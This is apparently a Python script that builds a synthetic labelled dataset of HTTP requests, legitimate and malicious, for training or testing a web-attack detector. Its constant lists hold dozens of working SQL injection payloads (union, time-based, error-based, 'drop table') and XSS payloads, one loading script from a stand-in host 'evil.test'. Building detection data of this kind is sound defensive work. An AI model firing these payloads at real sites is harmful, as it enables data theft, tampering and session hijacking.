"""Construction du jeu de requêtes HTTP étiquetées (synthétique).

Colonnes du CSV : groupe, label (0 légitime, 1 malveillante), categorie,
methode, url, corps. Toutes les variantes d'une même charge partagent le
même « groupe » : elles restent ensemble lors de la validation croisée.
"""

import csv
import random
from pathlib import Path
from urllib.parse import quote, quote_plus

from scanner.payloads import SQLI_BOOLEAN, SQLI_ERROR

CSV_PATH = Path(__file__).resolve().parent.parent / "data" / "requetes_etiquetees.csv"
FIELDS = ["groupe", "label", "categorie", "methode", "url", "corps"]

PATHS = ["/", "/search", "/user", "/login", "/products", "/contact",
         "/index.php", "/vulnerabilities/sqli/", "/vulnerabilities/xss_r/",
         "/api/items", "/blog/post", "/rest/products/search", "/comment"]
PARAMS = ["q", "id", "name", "search", "page", "user", "message", "category",
          "comment", "title", "ref", "lang"]

WORDS = ["velo", "casque", "cadenas", "python", "sécurité", "réseau", "tunis",
         "laptop", "phone", "chaise", "table", "livre", "montre", "camera",
         "apple juice", "green tea", "select", "union", "order", "drop",
         "script", "alert", "from", "where", "and", "or", "insert", "update"]
NAMES = ["alice", "bob", "carol", "O'Brien", "D'Angelo", "Jean-Pierre",
         "Ben Salah", "Amira", "L'Oréal", "Mc'Gregor", "N'Diaye"]
SENTENCES = [
    "please select your plan from the list", "union européenne et commerce",
    "drop me a line when you can", "I love this product <3",
    "the price is < 100 and > 50", "order by phone or online",
    "where can I insert the card?", "c'est très bien, merci !",
    "script de présentation du film", "1 or 2 bedrooms", "rock and roll",
    "a=b is not always true", "see you at 10:30 (room 4)", "50% off today",
    "how to update my profile", "delete key is broken", "O'Reilly books",
    "it's fine -- thanks", "AT&T invoice #42", "email me: a.b@example.com",
    "prix = 25 DT", "l'été", "d'accord", "the users' guide", '12" vinyl', "x > y", '"quoted title"', "C++ and C# courses",
    "from Monday to Friday", "alert me when it is back in stock",
]

SQLI = [
    "' or 'a'='a", "admin' --", "admin' #", "') or ('1'='1", '" or ""="',
    "' or 1=1 --", "' or 1=1#", "1' or '2'>'1", "or true --", "' or ''='",
    "' union select null--", "' union select null,null--",
    "1 union select 1,2,3", "-1 union all select user(),database()",
    "' union select username,password from users--",
    "1' order by 3--", "1' order by 10#", "' group by 1 having 1=1--",
    "1; drop table users--", "'; delete from logs; --",
    "1'; waitfor delay '0:0:5'--", "1' and sleep(5)#",
    "1' and benchmark(1000000,md5(1))-- -", "' or pg_sleep(5)--",
    "1' and extractvalue(1,concat(0x7e,version()))-- ",
    "1' and updatexml(1,concat(0x7e,user()),1)#",
    "' and (select count(*) from information_schema.tables)>0--",
    "1' and substring(@@version,1,1)='5", "1 and ascii(substr(user(),1,1))>64",
    "' or exists(select * from users)--", "1/**/or/**/1=1",
    "1'/**/union/**/select/**/1,2#", "UnIoN SeLeCt NULL,version()",
    "' or id is not null--", "1) or (1=1", "admin')--",
    "' and 1=0 union select 1--", "1 and 2>1", "1' and 'x'='x",
    "' or 'abc' like 'a%", "2 or 3=3#",
    "x'; insert into users values('a','b')--", "' having 1=1--",
    "';", "')", '")', "1''", "5'--", "a' or '",
]
XSS = [
    "<script>alert(1)</script>", "<script>alert('xss')</script>",
    "<script src=//evil.test/x.js></script>", "<ScRiPt>alert(1)</sCrIpT>",
    "<img src=x onerror=alert(1)>", "<img src=1 onerror=prompt(1)>",
    "<svg onload=alert(1)>", "<svg/onload=confirm(1)>",
    "<body onload=alert(1)>", "<iframe src=javascript:alert(1)>",
    '<a href="javascript:alert(1)">x</a>', "javascript:alert(document.cookie)",
    '" onmouseover="alert(1)', "' onfocus='alert(1)' autofocus='",
    "</textarea><script>alert(1)</script>", '"><script>alert(1)</script>',
    "';alert(1);//", "<details open ontoggle=alert(1)>",
    "<input autofocus onfocus=alert(1)>", "<marquee onstart=alert(1)>",
    "<video><source onerror=alert(1)>", "<object data=javascript:alert(1)>",
    "<math><mtext></mtext></math>", "<b onclick=alert(1)>click</b>",
    "<test123>", '"><abc>', "'><xyz id=1>", "<zz9 data-x=2>",
    "<qa42f1>", '"><u7c></u7c>', "<custom-tag-77a>", "'><k3 a=b>",
    "<script>/*test*/</script>", "<script>document.location='//x'</script>",
    "<style>@import 'x';</style>", "<meta http-equiv=refresh content=0>",
    "<form action=//x><button>go</button></form>",
    "<embed src=data:text/html,x>", "eval(atob('YWxlcnQoMSk='))",
    "<div style=x:expression(alert(1))>",
]


def _request(rng, value, group, label, category):
    path, param = rng.choice(PATHS), rng.choice(PARAMS)
    encoder = rng.choice([quote_plus, quote_plus, quote, str])
    query = f"{param}={encoder(value)}"
    if rng.random() < .4:
        extra = rng.choice(["Submit", "sort", "p"])
        query += f"&{extra}={rng.choice(['Submit', 'asc', '2'])}"
    if rng.random() < .25:
        method, url, body = "POST", path, query
    else:
        method, url, body = "GET", f"{path}?{query}", ""
    return {"groupe": group, "label": label, "categorie": category,
            "methode": method, "url": url, "corps": body}


def _generated_payloads(rng):
    """Familles variées : balises inconnues et guillemets isolés (sondes)."""
    letters = "abcdefghijklmnopqrstuvwxyz"
    for _ in range(60):
        tag = rng.choice(letters) + "".join(
            rng.choice(letters + "0123456789") for _ in range(rng.randrange(1, 10)))
        prefix = rng.choice(["", '">', "'>"])
        attribute = rng.choice(["", "", " id=x", " data-a=1"])
        yield "xss", f"{prefix}<{tag}{attribute}>"
    for _ in range(60):
        base = rng.choice(["", str(rng.randrange(1000)), rng.choice(WORDS)])
        yield "sqli", base + rng.choice(["'", "'", '"', "''", "';", "')", "\'"])


def build_rows(seed=18):
    """Jeu équilibré, reproductible, sans les charges exactes du scanner."""
    rng = random.Random(seed)
    excluded = set(SQLI_ERROR) | {p for pair in SQLI_BOOLEAN for p in pair}
    rows = []
    payloads = [("sqli", p) for p in SQLI] + [("xss", p) for p in XSS]
    for index, (category, payload) in enumerate(payloads):
        if payload in excluded:
            continue
        for _ in range(16):
            value = rng.choice(["", "", "1", "test", "abc "]) + payload
            if value in excluded:
                value = payload
            rows.append(_request(rng, value, f"m{index}", 1, category))
    for index, (category, value) in enumerate(_generated_payloads(rng)):
        if value in excluded:
            continue
        for _ in range(5):
            rows.append(_request(rng, value, f"g{index}", 1, category))

    for index in range(len(rows)):
        kind = rng.randrange(6)
        if kind == 0:
            value = rng.choice(WORDS)
        elif kind == 1:
            value = rng.choice(NAMES)
        elif kind == 2:
            value = str(rng.randrange(1, 100000))
        elif kind == 3:
            value = rng.choice(SENTENCES)
        elif kind == 4:
            value = f"{rng.choice(WORDS)} {rng.choice(WORDS)} {rng.randrange(99)}"
        else:
            value = f"{rng.choice(WORDS)}{rng.randrange(999)}@example.com"
        rows.append(_request(rng, value, f"l{index % 400}", 0, "legitime"))

    # Navigation simple : pages sans paramètre.
    for index in range(150):
        page = rng.choice(["", "about", "index.html", "help.php", "login.php"])
        rows.append({"groupe": f"n{index % 40}", "label": 0,
                     "categorie": "legitime", "methode": "GET",
                     "url": rng.choice(PATHS).rstrip("/") + "/" + page,
                     "corps": ""})
    rng.shuffle(rows)
    return rows


def write_csv(path=CSV_PATH):
    path = Path(path)
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", encoding="utf-8", newline="") as handle:
        writer = csv.DictWriter(handle, FIELDS, lineterminator="\n")
        writer.writeheader()
        writer.writerows(build_rows())
    return path


def load_rows(path=CSV_PATH):
    if not Path(path).exists():
        write_csv(path)
    with Path(path).open(encoding="utf-8", newline="") as handle:
        return list(csv.DictReader(handle))
